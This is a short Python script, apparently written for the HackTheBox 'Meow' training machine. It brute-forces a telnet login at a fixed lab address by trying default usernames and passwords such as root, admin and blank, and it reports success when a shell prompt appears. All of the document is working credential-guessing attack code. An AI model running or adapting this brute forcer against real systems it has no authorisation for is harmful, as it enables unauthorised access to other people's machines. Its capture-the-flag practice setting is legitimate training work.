#!/usr/bin/env python3
"""
Simple telnet brute forcer for HackTheBox Meow machine
"""
import socket
import time
import itertools

target = "10.129.125.16"
port = 23

# Common credentials for HTB Meow
usernames = ["root", "admin", "user", "test", "guest"]
passwords = ["root", "admin", "password", "123456", "", "meow"]

def try_login(username, password):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(3)
        sock.connect((target, port))
        
        # Try to receive banner
        time.sleep(0.5)
        try:
            sock.recv(1024)
        except:
            pass
        
        # Send username
        sock.sendall(f"{username}\n".encode())
        time.sleep(0.3)
        
        # Send password
        sock.sendall(f"{password}\n".encode())
        time.sleep(0.5)
        
        # Try to receive response
        try:
            response = sock.recv(1024)
            if b"#" in response or b"$" in response or b"correct" in response.lower():
                return True, response.decode('utf-8', errors='ignore')
        except:
            pass
        
        sock.close()
        return False, None
        
    except Exception as e:
        return False, str(e)

print(f"Testing {target}:{port} with common credentials...\n")

for username, password in itertools.product(usernames, passwords):
    print(f"Trying {username}/{password}...", end=" ")
    success, output = try_login(username, password)
    if success:
        print(f"[+] SUCCESS!\nOutput: {output}")
        break
    else:
        print("Failed")
    time.sleep(0.2)
else:
    print("\n[-] No valid credentials found with common list")